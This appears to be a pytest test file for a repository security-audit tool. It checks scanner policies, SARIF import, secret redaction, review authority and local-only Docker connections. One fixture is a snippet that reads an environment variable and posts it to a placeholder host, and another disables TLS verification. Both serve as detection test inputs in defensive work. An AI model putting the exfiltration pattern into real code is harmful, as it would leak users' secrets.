"""End-to-end report and review boundaries on inert, labeled inputs."""

import asyncio
import hashlib
import json
import os
import socket
from pathlib import Path

import pytest

from repoaudit import docker_host, orchestrator, scanners
from repoaudit.acquisition import Snapshot
from repoaudit.analysis import analyze, evidence
from repoaudit.config import Config
from repoaudit.models import Finding, Report
from repoaudit.providers import context
from repoaudit.reporting import render


@pytest.mark.skipif(
    not os.environ.get("REPOAUDIT_INTEGRATION_STATE"),
    reason="requires the pinned Semgrep image",
)
@pytest.mark.parametrize("legacy", [True, False])
def test_independent_semgrep_variants(monkeypatch, legacy):
    """These samples were frozen separately before reviewing the calibrated policy."""
    folder = Path(__file__).resolve().parents[1] / "fixtures/semgrep"
    raw = (folder / "independent.json").read_bytes()
    assert hashlib.sha256(raw).hexdigest() == (
        "e2cdbba40c900020331ea650d7b680eb1facff3d793c9cb7ddc96cc64e5b69d5"
    )
    samples = json.loads(raw)
    files = {
        prefix + name: text
        for name, _, pos, neg in samples
        for prefix, text in (("pos_", pos), ("neg_", neg))
    }
    if legacy:
        original = (folder / "v0211.yaml").read_bytes()
        digest = hashlib.sha256(original).hexdigest()
        assert (
            digest == "880e1f59165fae050272f83204e03657cb3041948881798e542f788d5841d4e4"
        )
        monkeypatch.setattr(scanners, "policy_bytes", lambda: original)
        monkeypatch.setattr(scanners, "provenance", lambda: {"sha256": digest})
    snap = Snapshot("synthetic", files=files)
    report = analyze(snap, "standard")
    config = Config(scanner_images={"semgrep": scanners.CATALOG["semgrep"]["image"]})
    asyncio.run(scanners.scanners(snap, report, config, True))
    check = next(c for c in report.checks if c.name == "semgrep")
    assert check.status == ("PASS" if legacy else "FINDINGS")
    counts = report.metadata["scanner_coverage"]["semgrep"]["counts"]
    assert counts["ANALYZED"] == (6 if legacy else 16)
    observed = [
        (f.evidence.file, f.id.rsplit(".", 1)[-1])
        for f in report.findings
        if f.id.startswith("semgrep/")
    ]
    expected = [] if legacy else [("pos_" + name, rule) for name, rule, _, _ in samples]
    assert sorted(observed) == sorted(expected)


def run(files, *, sarif=None, preview=False, native=False):
    snapshot = Snapshot("fixture", files=files)
    return asyncio.run(
        orchestrator.audit_snapshot(
            snapshot, "deep", True, True, Config(), preview, None, sarif, native
        )
    )


def import_fixture(tmp_path):
    def location(n):
        return {
            "physicalLocation": {
                "artifactLocation": {"uri": "a.js"},
                "region": {"startLine": n},
            }
        }

    alert = {
        "ruleId": "js/example",
        "level": "error",
        "message": {"text": "untrusted diagnostic"},
        "locations": [location(3)],
        "codeFlows": [
            {
                "threadFlows": [
                    {"locations": [{"location": location(n)} for n in (1, 3)]}
                ]
            }
        ],
    }
    doc = {
        "version": "2.1.0",
        "runs": [
            {
                "tool": {"driver": {"name": "CodeQL"}},
                "invocations": [{"executionSuccessful": True}],
                "results": [alert, alert],
            }
        ],
    }
    path = tmp_path / "input.sarif"
    path.write_text(json.dumps(doc))
    return path


def test_preview_after_codeql_dedup(tmp_path):
    r = run(
        {"a.js": "const source = get();\nconst x = source;\nsink(x);"},
        sarif=import_fixture(tmp_path),
        preview=True,
    )
    assert r.metadata["codeql_sarif"]["duplicates"] == 1
    assert len(r.semantic_reviews) == 1
    packet = json.loads(r.semantic_reviews[0]["preview"])
    assert packet["scanners"] == ["CodeQL"]
    assert "untrusted diagnostic" not in str(packet)
    assert any(
        e["operation"] == "CodeQL source" and e["line"] == 1
        for e in packet["evidence"].values()
    )
    assert r.metadata["llm_usage"]["requests_sent"] == 0
    assert r.findings[0].detection_method == "SARIF_IMPORT"
    assert r.findings[0].severity == "HIGH"
    assert r.metadata["manual_review_candidates"][0]["finding_index"] == 0
    assert any(
        g.get("scanner") == "CodeQL" and g["outcome"] == "UNKNOWN"
        for g in r.metadata["coverage_gaps"]
    )


def test_review_has_no_verdict_authority(monkeypatch):
    async def annotate(snapshot, view, config, enabled, preview, independent):
        assert preview and not enabled
        view.findings[0].severity = "INFO"
        view.findings.clear()
        view.checks.clear()
        view.metadata["rule_set_provenance"] = {}
        view.status = "NO_SIGNIFICANT_FINDINGS"
        view.semantic_reviews.append({"assessment": "plausible_legitimate"})

    monkeypatch.setattr(orchestrator, "review", annotate)
    r = run({"app.py": "verify=False"}, preview=True)
    assert r.semantic_reviews and r.findings[0].severity == "MEDIUM"
    assert r.status == "REVIEW_REQUIRED"
    assert r.metadata["rule_set_provenance"]["RepoAudit"]["yaml_rules"] > 0
    assert any(c.name == "rules" for c in r.checks)


def test_static_path_has_precise_links_and_no_intent():
    r = run(
        {
            "a.py": 'import os, requests\nvalue = os.getenv("FAKE_LABEL")\nrequests.post("https://example.invalid", data=value)\n'
        }
    )
    paths = [f for f in r.findings if f.detection_method == "STATIC_DATA_FLOW"]
    assert paths
    for f in paths:
        assert f.flow_indices and f.reachability == "UNKNOWN"
        assert f.finding_class == "Sensitive Data Flow"
        assert all(
            r.flows[i].path == [*f.supporting_evidence, f.evidence]
            for i in f.flow_indices
        )
    assert r.assessment["malicious_behavior"] == "NO_CONFIRMED_BEHAVIOR"
    doc = json.loads(render(r, "json"))
    assert doc["metadata"]["unresolved_security_questions"]
    assert doc["metadata"]["database_freshness"]["trivy"]["status"] == "UNKNOWN"
    assert all(
        f["classification_basis"] and f["analysis_limit"] and f["fingerprint"]
        for f in doc["findings"]
    )
    assert (
        Report.model_validate(doc).findings[0].fingerprint == r.findings[0].fingerprint
    )


def test_legacy_evidence_remains_readable():
    r = run({"a.py": "verify=False"})
    old = json.loads(render(r, "json"))
    row = old["findings"][0]
    del row["evidence"]["column"]
    for field in (
        "scanner",
        "fingerprint",
        "detection_method",
        "reachability",
        "flow_indices",
    ):
        del row[field]
    restored = Report.model_validate(old)
    assert restored.findings[0].evidence.column is None
    assert "startColumn" not in render(restored, "sarif")


def test_multiline_secret_withheld_across_review_tasks():
    s = Snapshot("fixture", files={"a.js": "first\nprivateCanary\ninspect(value);"})
    r = run(s.files)
    secret = Finding(
        id="gitleaks/test",
        severity="MEDIUM",
        confidence="HIGH",
        title="test",
        category="Credential Theft",
        recommendation="review",
        scanner_evidence=[{"EndLine": 2}],
        evidence=evidence("a.js", 1, "first", "test"),
    )
    r.findings.append(secret)
    target = secret.model_copy(
        update={
            "id": "CodeQL/js/check",
            "evidence": evidence("a.js", 3, "inspect(value);", "sink"),
            "scanner_evidence": [],
        }
    )
    packet = context(target, s, r)
    assert "privateCanary" not in json.dumps(packet)
    r.metadata["private_fixture"] = {
        "client_secret": "privateCanary",
        "authorization": "privateCanary",
    }
    for fmt in ("json", "sarif", "html", "markdown"):
        assert "privateCanary" not in render(r, fmt)


def test_invalid_semgrep_policy_isolated(monkeypatch):
    def broken():
        raise ValueError("untrusted raw message")

    async def capture(args, timeout):
        assert "run" not in args
        return 0, b""

    monkeypatch.setattr(scanners, "policy_bytes", broken)
    monkeypatch.setattr(scanners, "capture", capture)
    monkeypatch.setattr(scanners.shutil, "which", lambda _: "/usr/bin/docker")
    snap = Snapshot("fixture", files={"a.py": "value=1"})
    r = run(snap.files)
    r.checks.clear()
    asyncio.run(
        scanners.scanners(
            snap,
            r,
            Config(scanner_images={"semgrep": scanners.CATALOG["semgrep"]["image"]}),
            True,
        )
    )
    check = next(c for c in r.checks if c.name == "semgrep")
    assert check.status == "FAILED" and check.failure_reason == "INVALID_POLICY"
    assert r.metadata["scanner_coverage"]["semgrep"]["delivery"] == "NOT_SENT"
    assert "untrusted raw message" not in render(r, "json")


@pytest.mark.parametrize("native", [True, False])
def test_docker_host_is_local(monkeypatch, tmp_path, native):
    monkeypatch.setattr(docker_host.sys, "platform", "darwin" if native else "linux")
    monkeypatch.setenv("DOCKER_HOST", "tcp://example.invalid:1234")
    monkeypatch.setenv("HOME", str(tmp_path.resolve()))
    monkeypatch.setattr(docker_host.os.path, "lexists", lambda path: False)
    local = tmp_path.resolve() / ".orbstack/run/docker.sock"
    local.parent.mkdir(parents=True)
    with socket.socket(socket.AF_UNIX) as sock:
        monkeypatch.chdir(local.parent)
        sock.bind(local.name)
        assert docker_host.docker_host() == (
            f"--host=unix://{local}" if native else "--host=unix:///var/run/docker.sock"
        )
    local.unlink()
    local.symlink_to(tmp_path / "elsewhere")
    assert docker_host.docker_host() == "--host=unix:///var/run/docker.sock"
